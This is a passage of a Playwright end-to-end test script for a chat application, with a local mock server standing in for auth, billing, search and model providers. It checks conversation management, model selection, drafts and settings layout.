import assert from 'node:assert/strict';
import { unzipSync, strFromU8 } from 'fflate';
import { spawn } from 'node:child_process';
import { createServer } from 'node:http';
import { createHash, createHmac, randomBytes, randomUUID } from 'node:crypto';
import { mkdir } from 'node:fs/promises';
import { createRequire } from 'node:module';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { setTimeout as delay } from 'node:timers/promises';
import { billingFixtureEnv, createBillingFixture } from './fixtures/stripe-billing.mjs';

const appOrigin = 'http://127.0.0.1:3100';
const fixtureOrigin = 'http://127.0.0.1:3101';
assert.equal(process.env.NEXT_PUBLIC_SUPABASE_URL, fixtureOrigin, 'Use the local smoke-test backend.');
const require = createRequire(join(process.env.CHATOTL_BROWSER_DIR, 'package.json'));
const { chromium, webkit, devices } = require('playwright-core');
const webkitRecovery = process.env.CHATOTL_WEBKIT_RECOVERY === '1';
const screenshotDir = process.env.CHATOTL_SCREENSHOTS ?? 'browser-screenshots';

async function verifyConversationManagement(page, viewport) {
  // Dedicated synthetic chat; all AI calls go to the local fixture provider.
  const id = randomUUID();
  const original = 'Management fixture original prompt';
  const initial = [{id:randomUUID(),conversation_id:id,user_id:user.id,role:'user',content:original,created_at:'2021-01-01T12:00:00Z'},
    {id:randomUUID(),conversation_id:id,user_id:user.id,role:'assistant',content:'Management fixture original answer',created_at:'2021-01-01T12:00:01Z'}];
  conversations.push({id,user_id:user.id,title:'Management fixture',model:'deepseek-chat',updated_at:'2021-01-01T12:00:01Z',archived:false});
  messages.push(...initial);
  const docId = randomUUID();
  documents.push({id:docId,user_id:user.id,name:'Revision notes.txt',status:'ready',mime_type:'text/plain',size_bytes:42,created_at:'2021-01-01T12:00:00Z'});
  chunks.push({document_id:docId,user_id:user.id,chunk_index:0,content:'Revision fixture context: silver notebook.'});
  linkedDocs.push({conversation_id:id,document_id:docId,user_id:user.id});
  let initialSnapshot = JSON.stringify(initial);
  const open = async title => {
    if (viewport.width < 768) await page.getByRole('button',{name:'Open conversations',exact:true}).click();
    await page.getByRole('button',{name:title,exact:true}).click();
    await page.getByRole('heading',{name:title,exact:true}).waitFor();
  };
  await page.goto(appOrigin+'/chat');
  await open('Management fixture');
  await page.getByText('Management fixture original answer',{exact:true}).waitFor();

  const modelSelect = page.getByRole('combobox', { name: 'Chat response model', exact: true });
  assert.equal(await modelSelect.inputValue(), 'deepseek-chat');
  await page.route('**/rest/v1/conversations?*', route => {
    if (route.request().method() === 'PATCH' &&
        route.request().postDataJSON()?.model === 'otl-nano53-preview') {
      return route.fulfill({ status: 503, json: { message: 'fixture model update unavailable' } });
    }
    return route.fallback();
  });
  await modelSelect.selectOption('otl-nano53-preview');
  await page.getByRole('alert').filter({ hasText: 'Could not confirm the model change' }).waitFor();
  assert.equal(await modelSelect.inputValue(), 'deepseek-chat', 'A rejected model update must not change the selected model.');
  assert.equal(conversations.find(row => row.id === id).model, 'deepseek-chat');
  await page.unroute('**/rest/v1/conversations?*');

  await modelSelect.selectOption('otl-nano53-preview');
  await page.waitForFunction(() => document.querySelector('#chat-model-select')?.value === 'otl-nano53-preview');
  assert.equal(conversations.find(row => row.id === id).model, 'otl-nano53-preview');
  const nanoWarning = page.getByRole('note', { name: 'OTL Nano53 experimental warning', exact: true });
  await nanoWarning.waitFor();
  assert.match(await nanoWarning.innerText(), /incomplete, incorrect, or nonsensical/);
  await page.reload();
  await open('Management fixture');
  assert.equal(await page.getByRole('combobox', { name: 'Chat response model', exact: true }).inputValue(), 'otl-nano53-preview');
  await page.getByRole('note', { name: 'OTL Nano53 experimental warning', exact: true }).waitFor();

  const quotaBeforeNanoRequest = quotaConsumes;
  const nanoPrompt = 'Check Nano53 preview availability';
  await page.getByRole('textbox', { name: 'Chat message', exact: true }).fill(nanoPrompt);
  await page.getByRole('button', { name: 'Send message', exact: true }).click();
  await page.getByRole('alert').filter({ hasText: 'OTL Nano53 Preview is not connected yet' }).waitFor();
  assert.equal(quotaConsumes, quotaBeforeNanoRequest, 'Unavailable Nano53 must not consume a message credit.');
  assert.equal(messages.filter(row => row.conversation_id === id && row.role === 'assistant').length, 1,
    'An unavailable Nano53 request must not save a fake assistant response.');
  assert.ok(messages.some(row => row.conversation_id === id && row.role === 'user' && row.content === nanoPrompt));
  initialSnapshot = JSON.stringify(messages.filter(row => row.conversation_id === id));

  await page.getByRole('combobox', { name: 'Chat response model', exact: true }).selectOption('deepseek-chat');
  await page.waitForFunction(() => document.querySelector('#chat-model-select')?.value === 'deepseek-chat');
  assert.equal(conversations.find(row => row.id === id).model, 'deepseek-chat');
  assert.equal(await page.getByRole('note', { name: 'OTL Nano53 experimental warning', exact: true }).count(), 0);
  console.log('Nano53 selector persistence, warning, fail-closed no-credit response, and DeepSeek recovery passed at ' + viewport.width + 'px.');

  await page.getByRole('button',{name:'Rename conversation',exact:true}).click();
  const rename = page.getByRole('dialog',{name:'Rename conversation',exact:true});
  await rename.getByLabel('Conversation name').fill('   ');
  assert.equal(await rename.getByRole('button',{name:'Save name'}).isDisabled(),true);
  await rename.getByLabel('Conversation name').fill('Renamed fixture');
  await page.route('**/rest/v1/conversations?*',route => route.request().method()==='PATCH' ?
    route.fulfill({status:503,json:{message:'fixture unavailable'}}) : route.fallback());
  await rename.getByRole('button',{name:'Save name'}).click();
  await rename.getByRole('alert').waitFor();
  assert.equal(await rename.getByLabel('Conversation name').inputValue(),'Renamed fixture');
  await page.unroute('**/rest/v1/conversations?*');
  await rename.getByRole('button',{name:'Save name'}).click();
  await rename.waitFor({state:'hidden'});
  await page.getByRole('heading',{name:'Renamed fixture',exact:true}).waitFor();
  assert.equal(conversations.find(row=>row.id===id).title,'Renamed fixture');
  await page.reload();
  await open('Renamed fixture');
  await page.getByText('Management fixture original answer',{exact:true}).waitFor();
  await page.locator('article').filter({ hasText: original }).getByRole('button',{name:'Edit in new chat',exact:true}).click();
  const edit = page.getByRole('dialog',{name:'Edit message in a new chat',exact:true});
  assert.equal(await edit.getByRole('button',{name:'Create revised chat'}).isDisabled(),true);
  await edit.getByLabel('Revised message').fill('Management fixture revised prompt');
  const includeFile = edit.getByRole('checkbox',{name:'Revision notes.txt',exact:true});
  await includeFile.waitFor();
  assert.equal(await includeFile.isChecked(),false);
  await includeFile.check();
  await edit.getByRole('button',{name:'Create revised chat'}).click();
  await page.getByRole('heading',{name:'Edited: Renamed fixture',exact:true}).waitFor();
  await page.getByText('A saved fixture reply.',{exact:true}).waitFor();
  const edited=conversations.find(row=>row.title==='Edited: Renamed fixture');
  assert.deepEqual(messages.filter(row=>row.conversation_id===edited.id).map(row=>row.content),['Management fixture revised prompt','A saved fixture reply.']);
  assert.deepEqual(linkedDocs.filter(row=>row.conversation_id===edited.id).map(row=>row.document_id),[docId]);
  await page.getByRole('button',{name:'Detach Revision notes.txt',exact:true}).waitFor();
  await open('Renamed fixture');
  await page.getByText('Management fixture original answer',{exact:true}).waitFor();
  await page.getByRole('button',{name:'Regenerate in new chat',exact:true}).click();
  const regen=page.getByRole('dialog',{name:'Regenerate in a new chat',exact:true});
  await regen.getByRole('button',{name:'Regenerate reply',exact:true}).click();
  await page.getByRole('heading',{name:'Regenerated: Renamed fixture',exact:true}).waitFor();
  await page.getByText('A saved fixture reply.',{exact:true}).waitFor();
  const generated=conversations.find(row=>row.title==='Regenerated: Renamed fixture');
  assert.deepEqual(messages.filter(row=>row.conversation_id===generated.id).map(row=>row.content),[original,'A saved fixture reply.']);
  assert.equal(JSON.stringify(messages.filter(row=>row.conversation_id===id)),initialSnapshot);
  assert.deepEqual(linkedDocs.filter(row=>row.conversation_id===generated.id),[]);
  assert.deepEqual(linkedDocs.filter(row=>row.conversation_id===id).map(row=>row.document_id),[docId]);
  assert.equal(await page.evaluate(()=>document.documentElement.scrollWidth>document.documentElement.clientWidth),false);
  const draftComposer = page.getByRole('textbox',{name:'Chat message',exact:true});
  await draftComposer.fill('Unsent regenerated draft');
  await open('Renamed fixture');
  assert.equal(await draftComposer.inputValue(),'');
  await draftComposer.fill('Unsent original draft');
  await open('Regenerated: Renamed fixture');
  assert.equal(await draftComposer.inputValue(),'Unsent regenerated draft');
  if (viewport.width < 768) await page.getByRole('button',{name:'Open conversations',exact:true}).click();
  await page.getByRole('button',{name:'New chat',exact:true}).click();
  assert.equal(await draftComposer.inputValue(),'');
  await draftComposer.fill('Unsent new chat draft');
  await open('Renamed fixture');
  assert.equal(await draftComposer.inputValue(),'Unsent original draft');
  if (viewport.width < 768) await page.getByRole('button',{name:'Open conversations',exact:true}).click();
  await page.getByRole('button',{name:'New chat',exact:true}).click();
  assert.equal(await draftComposer.inputValue(),'Unsent new chat draft');
  await draftComposer.fill('');
  assert.equal(JSON.stringify(messages.filter(row=>row.conversation_id===id)),initialSnapshot);
  console.log('Per-conversation unsent draft isolation passed at '+viewport.width+'px.');
  console.log('Conversation rename recovery, edit and regeneration preserve original history at '+viewport.width+'px.');
}

async function verifyComposerLimit(page) {
  const composer = page.getByRole('textbox',{name:'Chat message',exact:true});
  const send = page.getByRole('button',{name:'Send message',exact:true});
  const previous = await composer.inputValue();
  const oversized = 'x'.repeat(200001);
  await composer.fill(oversized);
  await page.getByText(/Shorten your message by 1 character/).waitFor();
  assert.equal(await composer.getAttribute('aria-invalid'),'true');
  assert.equal(await send.isDisabled(),true);
  await composer.press('Control+Enter');
  assert.equal(await composer.inputValue(),oversized);
  await composer.fill(previous);
  assert.equal(await page.locator('#composer-limit-note').count(),0);
}

async function verifyProjectSearch(page) {
  const search = page.getByRole('searchbox',{name:'Search projects',exact:true});
  await search.waitFor();
  const selection = page.getByLabel('Choose a project',{exact:true});
  const current = await selection.inputValue();
  await search.fill('not a matching project 917');
  await page.getByText('No matching projects.',{exact:true}).waitFor();
  assert.equal(await selection.inputValue(),current);
  await page.getByRole('button',{name:'Clear project search',exact:true}).click();
  assert.equal(await search.inputValue(),'');
  assert.equal(await search.evaluate(el=>el===document.activeElement),true);
}

async function verifyWorkspaceDraftGuard(page) {
  const settings = page.locator('details').filter({has:page.getByText('Project settings',{exact:true})});
  await settings.waitFor();
  if (!(await settings.evaluate(el=>el.open))) await settings.locator('summary').click();
  const name = page.getByLabel('Project name',{exact:true});
  const original = await name.inputValue();
  const changed = original.slice(0,80) + ' unsaved';
  await name.fill(changed);
  await page.getByText('Unsaved changes',{exact:true}).waitFor();
  const url = page.url();
  const dialogPromise = page.waitForEvent('dialog');
  const startNew = page.getByRole('button',{name:'New project',exact:true}).click();
  const dialog = await dialogPromise;
  assert.equal(dialog.type(),'confirm');
  assert.equal(dialog.message(),'Discard unsaved workspace settings?');
  await dialog.dismiss();
  await startNew;
  assert.equal(page.url(),url);
  assert.equal(await name.inputValue(),changed);
  // Returning to the saved value clears the guard without making a database write.
  await name.fill(original);
  await page.getByText('Unsaved changes',{exact:true}).waitFor({state:'hidden'});
  console.log('Workspace draft discard cancellation and dirty-state recovery passed.');
}

async function verifySettingsLayout(page, viewport) {
  await page.goto(appOrigin + '/settings');
  await page.locator('#personal-instructions:enabled').waitFor();
  const main = page.getByRole('main');
  assert.equal(await main.evaluate(el => getComputedStyle(el).overflowY === 'hidden'), false, 'Settings must not inherit chat clipping.');
  const usage = page.getByRole('progressbar', { name: 'Monthly message usage' });
  assert.ok(await usage.getAttribute('aria-valuenow') !== null, 'Loaded usage must have an accessible value.');
  assert.equal(await page.locator('#personal-instructions').evaluate(el => parseFloat(getComputedStyle(el).fontSize) >= 16), true, 'Avoid iOS input zoom.');
  const signOut = page.getByRole('button', { name: 'Sign out', exact: true });
  await signOut.scrollIntoViewIfNeeded();
  const box = await signOut.boundingBox();
  assert.ok(box && box.y >= -1 && box.y + box.height <= viewport.height + 1 && box.height >= 44, 'Sign out must be reachable at all viewport sizes.');
  if (viewport.width <= 390 || viewport.height <= 390) {
    assert.ok(await page.evaluate(() => document.scrollingElement.scrollHeight > innerHeight), 'Mobile Settings must scroll.');
    assert.ok(await page.evaluate(() => document.scrollingElement.scrollTop > 0), 'Lower account controls must be reachable through document scrolling.');
  }
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth), false, 'Settings must not overflow horizontally.');
  await page.screenshot({ path: join(screenshotDir, 'settings-' + (webkitRecovery ? 'webkit-' : 'chromium-') + viewport.width + '.png') });
  console.log('Settings scroll, touch targets and usage accessibility passed at ' + viewport.width + 'x' + viewport.height + '.');
}

const user = {
  id: randomUUID(), aud: 'authenticated', role: 'authenticated', email: 'test@example.test',
  app_metadata: {}, user_metadata: {}, created_at: new Date().toISOString(),
};
const now = Math.floor(Date.now() / 1000);
const claims = { sub: user.id, role: 'authenticated', aud: 'authenticated', iat: now, exp: now + 3600 };
const jwtHeader = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
const jwtBody = Buffer.from(JSON.stringify(claims)).toString('base64url');
const signature = createHmac('sha256', randomBytes(32)).update(jwtHeader + '.' + jwtBody).digest('base64url');
const session = { access_token: [jwtHeader, jwtBody, signature].join('.'), refresh_token: 'fixture-refresh',
  expires_in: 3600, expires_at: claims.exp, token_type: 'bearer', user };
let conversations = [];
let quotaConsumes = 0;
let workspaces = [];
let workspaceRuns = [];
let teamLaunchRequests = [];
let projectModelCalls = [];
let projectWasRateLimited = false;
const cronSecret = 'fixture-cron-secret-safe';
let messages = [];
let interruptedAttempts = 0;
let unconfirmedAttempts = 0;
let stoppedAttempts = 0;
let providerStopped = false;
let unavailableIdeaReplyId = null;
let personalInstructions = '';
let chatIdeaButtons = true;
let chatIdeaButtonsColumn = true;
let searchQueries = [];
const oauthCodes = new Map();
let documents = [];
let registrationRace = null;
let chunks = [];
let rankedRetrievalAvailable = false;
let linkedDocs = [];
let fusionSources = [];
const storage = new Map();
const imageStorage = new Map();
let imageGenerations = [];
let imageRequests = [];
let subscription = null;
let billing = createBillingFixture(user);
const imageBytes = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAAD0lEQVR4AQEEAPv/ACiglgJSAV+JsaD+AAAAAElFTkSuQmCC', 'base64');
const fixtureFileText = 'The tide pool schedule starts at 8 a.m.';
const fixtureInstructions = 'Always give a one-sentence summary first.';
const interruptedPrompt = 'Interrupt the fixture reply';
const retriedAnswer = 'A completed reply after trying again.';
const unconfirmedPrompt = 'Leave the reply save unconfirmed';
const unconfirmedAnswer = 'A reply saved before the connection failed.';
const legacyInstructions = 'Use short paragraphs.';
const workspaceGoal = 'Build a fixture project guide.';
const workspaceCriteria = 'Include a checklist and a review step.';
const workspaceRequiredFiles = ['README.md', 'src/launch-checklist.md'];
const reviewFeedback = 'Add a short launch checklist.';
const workspaceDirections = [
  { title: 'Pocket field guide', instruction: 'Create a condensed guide a visitor can carry while reviewing the project.' },
  { title: 'Guided launch', instruction: 'Turn the project guide into a step-by-step launch checklist.' },
  { title: 'Team workshop kit', instruction: 'Develop a facilitator guide and activities for a kickoff workshop.' },
];
const endRunFeedback = 'Create the “Guided launch” version. Turn the project guide into a step-by-step launch checklist.';
const ideaPrompt = 'I have an idea for a community garden app.';
const exactOutputPrompt = 'Brainstorm a name for a book swap. Return only JSON with the key name.';
const ideasOffPrompt = 'Brainstorm ways to organize a neighborhood book swap.';
const ideasOffReply = 'Set up tables by genre so visitors can browse quickly.';
const chatDirections = [
  { title: 'Plot planner', instruction: 'Build a garden app that helps neighbors reserve and plan their plots.' },
  { title: 'Harvest exchange', instruction: 'Build a garden app for sharing surplus produce with neighbors.' },
  { title: 'Beginner coach', instruction: 'Build a garden app with guided planting lessons for new growers.' },
];
const chosenChatPrompt = 'Create the “Harvest exchange” version. Build a garden app for sharing surplus produce with neighbors.';
const secondChatPrompt = 'Create the “Plot planner” version. Build a garden app that helps neighbors reserve and plan their plots.';
const nextHarvestDirections = [
  { title: 'Seasonal listings', instruction: 'Add a harvest-sharing list for what is available each season.' },
  { title: 'Pickup reminders', instruction: 'Add reminders for the pickup times in the exchange draft.' },
  { title: 'Neighbor pilot', instruction: 'Create a pilot for five gardeners using the exchange draft.' },
];
const seasonalPrompt = 'Create the “Seasonal listings” version. Add a harvest-sharing list for what is available each season.';
const seasonalReply = 'Added a spring, summer, and fall harvest list to the exchange.';
const nextSeasonalDirections = [
  { title: 'Availability filters', instruction: 'Let members filter the seasonal list by what is available today.' },
  { title: 'Co-op handoff', instruction: 'Write a handoff guide for a co-op to maintain the seasonal list.' },
  { title: 'Season calendar', instruction: 'Create a calendar view using the seasonal harvest list.' },
];
const laterChatMessage = 'Set this idea aside while we discuss a different topic.';
let endingStepGate;
let endingStepStarted = false;
const fixtureSource = 'https://example.test/today';

function readableWorkspaceFiles(workspace) {
  if (!workspace) return [];
  return linkedDocs.filter((link) => link.conversation_id === workspace.conversation_id && link.user_id === workspace.user_id &&
    documents.some((doc) => doc.id === link.document_id && doc.user_id === workspace.user_id && doc.status === 'ready'))
    .slice(0, 4).map(({ document_id }) => document_id);
}

async function readBody(request) {
  let body = '';
  for await (const chunk of request) body += chunk;
  return body ? JSON.parse(body) : null;
}

const fixture = createServer(async (request, response) => {
  try {
    const url = new URL(request.url, fixtureOrigin);
    const { pathname } = url;
    response.setHeader('access-control-allow-origin', appOrigin);
    response.setHeader('access-control-allow-methods', 'GET, POST, PATCH, DELETE, OPTIONS');
    response.setHeader('access-control-allow-headers', request.headers['access-control-request-headers'] ?? '*');
    if (request.method === 'OPTIONS') { response.writeHead(204).end(); return; }
    const json = (data, code = 200) => response.writeHead(code, {
      'content-type': 'application/json', 'cache-control': 'no-store',
    }).end(JSON.stringify(data));
    if (pathname === '/auth/v1/token' && request.method === 'POST') {
      const body = await readBody(request);
      if (url.searchParams.get('grant_type') === 'pkce') {
        const hash = createHash('sha256').update(body?.code_verifier ?? '').digest('base64url');
        if (!oauthCodes.has(body?.auth_code) || oauthCodes.get(body.auth_code) !== hash) {
          json({ message: 'code challenge does not match previously saved code verifier' }, 400);
        } else {
          oauthCodes.delete(body.auth_code);
          json(session);
        }
        return;
      }
      if (body?.email !== user.email || body.password !== 'fixture-only-password') {
        json({ message: 'Invalid credentials' }, 400);
      } else json(session);
      return;
    }
    if (pathname.startsWith('/fixture/stripe/')) {
      await billing.handleStripe(request, url, json);
      return;
    }
    if (pathname === '/fixture/web-search') {
      if (request.headers.authorization !== 'Bearer fixture-search-token') {
        json({ error: 'Missing fixture token' }, 401); return;
      }
      assert.equal(request.method, 'POST');
      const search = await readBody(request);
      assert.equal(search.search_depth, 'basic');
      assert.equal(search.auto_parameters, false);
      const { query } = search;
      searchQueries.push(query);
      if (query === 'Search outage') { json({ error: 'Unavailable' }, 503); return; }
      json({ results: [{ title: 'Fixture News', content: 'A source excerpt', url: fixtureSource }] });
      return;
    }
    if (pathname === '/fixture/reference/wikipedia') {
      assert.equal(url.searchParams.get('gsrsearch'), 'Toronto');
      json({ query: { pages: [{ pageid: 30075, title: 'Toronto', extract: 'Toronto is a fixture city on Lake Ontario.', index: 1 }] } });
      return;
    }
    if (pathname === '/fixture/reference/github/repos/vercel/next.js') {
      json({ private: false, description: 'A fixture web framework', language: 'TypeScript', default_branch: 'canary',
        stargazers_count: 100, license: { spdx_id: 'MIT' } });
      return;
    }
    if (pathname === '/fixture/reference/github/repos/vercel/next.js/readme') {
      assert.equal(request.headers.accept, 'application/vnd.github.raw+json');
      response.writeHead(200, { 'content-type': 'text/plain' }).end('# Fixture Next.js README\nInstall the framework to start.');
      return;
    }
    if (pathname === '/fixture/reference/currency') {
      assert.equal(url.searchParams.get('base'), 'USD');
      assert.equal(url.searchParams.get('quotes'), 'CAD');
      json([{ date: '2026-12-03', base: 'USD', quote: 'CAD', rate: 1.375 }]);
      return;
    }
    if (pathname === '/fixture/deepseek-workspace') {
      assert.equal(request.headers.authorization, 'Bearer fixture-deepseek-workspace');
      const body = await readBody(request);
      assert.equal(body.response_format.type, 'json_object');
      assert.ok(body.messages[0].content.includes('Use plain language in those three fields.'));
      assert.ok(body.messages[0].content.includes('Keep code, commands, file paths'));
      const task = JSON.parse(body.messages.at(-1).content);
      const tier = body.model === 'deepseek-flash' ? 'pro' : 'unlimited';
      assert.equal(body.model, tier === 'pro' ? 'deepseek-flash' : 'deepseek-v4-pro');
      assert.equal(body.reasoning_effort, tier === 'pro' ? 'low' : 'high');
      assert.equal(task.brief.goal, workspaceGoal);
      assert.deepEqual(task.brief.requiredFiles, workspaceRequiredFiles);
      if (tier === 'pro') {
        assert.deepEqual(task.attachedFileExcerpts, [{ document_name: 'fixture.txt', chunk_index: 0, excerpt: fixtureFileText }]);
      } else assert.deepEqual(task.attachedFileExcerpts, []);
      if (task.feedback === endRunFeedback) {
        if (task.step === 1) {
          assert.equal(task.previous.artifact, 'Initial fixture draft');
          assert.deepEqual(task.previous.files.map(({ path }) => path), ['README.md', 'src/index.js', 'temporary.txt']);
          assert.equal(task.previous.files[1].content, 'export const status = "draft";');
        }
        if (task.step === 2) {
          endingStepStarted = true;
          await endingStepGate;
        }
        const content = JSON.stringify({
          summary: 'Fixture result',
          artifact: task.step === 1 ? 'Saved draft before ending' : 'Late result to discard',
          nextStep: 'Revise the wording',
          readyForReview: false,
        });
        json({ choices: [{ finish_reason: 'stop', message: { content } }] }); return;
      }
      if (task.step > 1) {
        assert.equal(task.previous.artifact, 'Initial fixture draft');
        assert.ok(task.previous.files.some(({ path }) => path === 'README.md'));
        assert.deepEqual(task.previous.requiredFileChecks, [
          { path: 'README.md', status: 'present' },
          { path: 'src/launch-checklist.md', status: 'missing' },
        ]);
      }
      if (tier === 'unlimited') {
        assert.equal(task.feedback, reviewFeedback);
        assert.equal(task.previous.artifact, 'Fixture project ready for review');
        assert.deepEqual(task.previous.files.map(({ path }) => path), ['README.md', 'src/index.js', 'src/launch-checklist.md']);
      }
      projectModelCalls.push({ model: body.model, step: task.step, webSearch: task.reference !== null });
      if (tier === 'pro' && task.step === 2 && !projectWasRateLimited) {
        projectWasRateLimited = true;
        response.setHeader('Retry-After', '180');
        json({ error: { message: 'Synthetic DeepSeek rate limit' } }, 429); return;
      }
      const more = tier === 'pro' && task.step === 1;
      const content = JSON.stringify({
        summary: more ? 'Made the first project draft.' : 'Prepared a draft for review.',
        artifact: more ? 'Initial fixture draft' : tier === 'unlimited' ? 'Revised fixture draft with launch checklist' : 'Fixture project ready for review',
        nextStep: '',
        readyForReview: true,
        files: more ? [
          { path: 'README.md', content: '# Fixture project' },
          { path: 'src/index.js', content: 'export const status = "draft";' },
          { path: 'temporary.txt', content: '<strong>Remove this rough note.</strong>' },
        ] : [
          { path: 'src/index.js', content: tier === 'unlimited' ? 'export const status = "launch checklist";' : 'export const status = "review";' },
          ...(tier === 'pro' ? [{ path: 'src/launch-checklist.md', content: '# Launch checklist' }] : []),
        ],
        removeFiles: more ? [] : ['temporary.txt'],
        directions: workspaceDirections,
      });
      json({ choices: [{ finish_reason: 'stop', message: { content } }] }); return;
    }
    if (pathname === '/v1/chat/completions') {
      if (request.headers.authorization !== 'Bearer ci-placeholder') { json({ error: 'Unauthorized' }, 401); return; }
      const body = await readBody(request);
      const question = body.messages.at(-1)?.content;
      const systemMessages = body.messages.filter(({ role }) => role === 'system');
      if (question === 'Management fixture revised prompt') assert.ok(systemMessages.some(({content})=>content.includes('Revision fixture context: silver notebook.')), 'Selected revision file must reach provider');
      const repairsDirections = systemMessages.some(({ content }) => content.includes('The selected request and finished reply are provided as data.'));
      if (repairsDirections) {
        assert.notEqual(body.stream, true);
        assert.deepEqual(JSON.parse(question), {
          selectedRequest: chosenChatPrompt,
          finishedReply: 'Created a draft for the harvest exchange.',
        });
        assert.ok(systemMessages.some(({ content }) =>
          content.includes(JSON.stringify(chatDirections.map(({ title }) => title)))));
        json({ choices: [{ message: { content: JSON.stringify(nextHarvestDirections) } }] });
        return;
      }
      assert.ok(systemMessages.some(({ content }) =>
        content.includes('Use everyday language and short paragraphs when the user has no style preference.')));
      if (question === ideasOffPrompt) {
        assert.ok(systemMessages.some(({ content }) =>
          content.includes('follow the current request first') && content.includes('return just that output')));
        assert.ok(systemMessages.some(({ content }) => content.includes(fixtureInstructions)));
        assert.ok(systemMessages.every(({ content }) => !content.includes('[[CHATOTL_DIRECTIONS_')));
        if (body.stream === true) {
          response.writeHead(200, { 'content-type': 'text/event-stream' });
          response.end('data: ' + JSON.stringify({ choices: [{ delta: { content: ideasOffReply } }] }) + '\n\ndata: [DONE]\n\n');
        } else {
          json({ choices: [{ message: { content: ideasOffReply } }] });
        }
        return;
      }
      if (body.stream !== true) {
        assert.ok(systemMessages.some(({ content }) =>
          content.includes('Use short Markdown headings when they help the reader follow the notes.') &&
          content.includes('Keep a [source:xxxxxxxx] tag')));
        json({ choices: [{ message: { content: 'Fixture combined context.' } }] }); return;
      }
      assert.ok(systemMessages.some(({ content }) => content.includes('follow the current request first')));
      if (question === 'What does my file say?' && !body.messages.some(({ content }) => content.includes(fixtureFileText))) {
        json({ error: 'Missing uploaded file context' }, 400); return;
      }
      if (question === 'What does my file say?') {
        const grounding = systemMessages.find(({ content }) => content.startsWith('ATTACHED FILE CONTEXT'))?.content;
        assert.ok(grounding, 'Ranked file context must reach the provider.');
        assert.equal((grounding.match(/\[file:fixture\.txt chunk:\d+\]/g) ?? []).length, 10);
        assert.ok(grounding.indexOf('[file:fixture.txt chunk:18]') < grounding.indexOf('[file:fixture.txt chunk:1]'));
        assert.ok(grounding.includes('file say ranked evidence marker'));
        assert.equal(grounding.includes('outside candidate window marker'), rankedRetrievalAvailable);
        if (rankedRetrievalAvailable) assert.ok(grounding.startsWith('ATTACHED FILE CONTEXT') && grounding.indexOf('[file:fixture.txt chunk:51]') < grounding.indexOf('[file:fixture.txt chunk:1]'));
      }
      if (question === 'Find today’s fixture news' && !body.messages.some(({ content }) => content.includes('A source excerpt'))) {
        json({ error: 'Missing search context' }, 400); return;
      }
      if (question === 'Find today’s fixture news' && !body.messages.some(({ content }) => content.includes(fixtureInstructions))) {
        json({ error: 'Missing personal instructions' }, 400); return;
      }
      if (question === 'Review the fixture project' && !body.messages.some(({ content }) =>
        content.includes(workspaceGoal) && content.includes(workspaceCriteria))) {
        json({ error: 'Missing project context' }, 400); return;
      }
      const referenceExpectations = {
        'Summarize the Wikipedia fixture': ['WIKIPEDIA RESULTS', 'fixture city on Lake Ontario', 'Wikipedia fixture answer [1].'],
        'Explain the GitHub fixture': ['GITHUB RESULTS', 'Fixture Next.js README', 'GitHub fixture answer [1].'],
        'Show the converted amount and date': ['CURRENCY CONVERTER RESULTS', '100 USD = 137.5 CAD', '100 USD equals 137.5 CAD at the published December 3 rate [1].'],
      };
      const referenceExpectation = referenceExpectations[question];
      const lines = (content) => 'data: ' + JSON.stringify({ choices: [{ delta: { content } }] }) + '\n\n';
      const directionMarker = systemMessages.find(({ content }) => content.includes('[[CHATOTL_DIRECTIONS_'))?.content
        .match(/\n\n\[\[CHATOTL_DIRECTIONS_[a-f0-9-]{36}\]\]\n/)?.[0];
      response.writeHead(200, { 'content-type': 'text/event-stream' });
      if (referenceExpectation) {
        const [heading, evidence, reply] = referenceExpectation;
        assert.ok(body.messages.some(({ role, content }) => role === 'system' &&
          content.startsWith(heading) && content.includes(evidence)));
        response.end(lines(reply) + 'data: [DONE]\n\n');
      } else if (question === exactOutputPrompt) {
        assert.ok(body.messages.some(({ role, content }) => role === 'system' &&
          content.includes('The requested output takes priority over these optional directions.')));
        response.end(lines('{"name":"Book Swap Sunday"}') + 'data: [DONE]\n\n');
      } else if (question === ideaPrompt) {
        if (!chatIdeaButtonsColumn) {
          assert.ok(systemMessages.some(({ content }) => content.includes(legacyInstructions)));
        }
        assert.ok(directionMarker, 'The idea must receive a direction marker.');
        response.end(lines('A community garden app can serve different needs.') +
          lines(directionMarker.slice(0, 12)) + lines(directionMarker.slice(12)) +
          lines(JSON.stringify(chatDirections)) + 'data: [DONE]\n\n');
      } else if (question === chosenChatPrompt || question === secondChatPrompt) {
        assert.ok(body.messages.some(({ role, content }) => role === 'assistant' &&
          content === 'A community garden app can serve different needs.'));
        assert.ok(body.messages.some(({ role, content }) => role === 'system' &&
          content.includes(workspaceGoal) && content.includes(workspaceCriteria)));
        assert.ok(body.messages.every(({ content }) => content !== laterChatMessage));
        if (question === secondChatPrompt) {
          assert.ok(body.messages.every(({ content }) => content !== chosenChatPrompt));
        }
        assert.ok(systemMessages.some(({ content }) => content.includes('The user selected an idea direction.') &&
          content.includes(JSON.stringify(chatDirections.map(({ title }) => title)))));
        assert.ok(directionMarker);
        const harvest = question === chosenChatPrompt;
        const reply = harvest ? 'Created a draft for the harvest exchange.' : 'Created a draft for the plot planner.';
        const directions = harvest ? chatDirections : [
          { title: 'Plot waitlist', instruction: 'Add a waitlist to the plot planner.' },
          { title: 'Plot map', instruction: 'Draw a map of bookable garden plots.' },
          { title: 'Weekend pilot', instruction: 'Prepare a weekend test of plot reservations.' },
        ];
        response.end(lines(reply) + lines(directionMarker + JSON.stringify(directions)) + 'data: [DONE]\n\n');
      } else if (question === seasonalPrompt) {
        assert.ok(body.messages.some(({ role, content }) => role === 'assistant' &&
          content === 'Created a draft for the harvest exchange.'));
        assert.ok(body.messages.some(({ role, content }) => role === 'user' && content === chosenChatPrompt));
        assert.ok(body.messages.every(({ content }) => content !== secondChatPrompt && content !== laterChatMessage));
        assert.ok(systemMessages.some(({ content }) => content.includes('The user selected an idea direction.') &&
          content.includes(JSON.stringify(nextHarvestDirections.map(({ title }) => title)))));
        assert.ok(directionMarker);
        response.end(lines(seasonalReply) + lines(directionMarker + JSON.stringify(nextSeasonalDirections)) + 'data: [DONE]\n\n');
      } else if (question === interruptedPrompt) {
        interruptedAttempts++;
        assert.equal(body.messages.filter(({ role, content }) => role === 'user' && content === interruptedPrompt).length, 1);
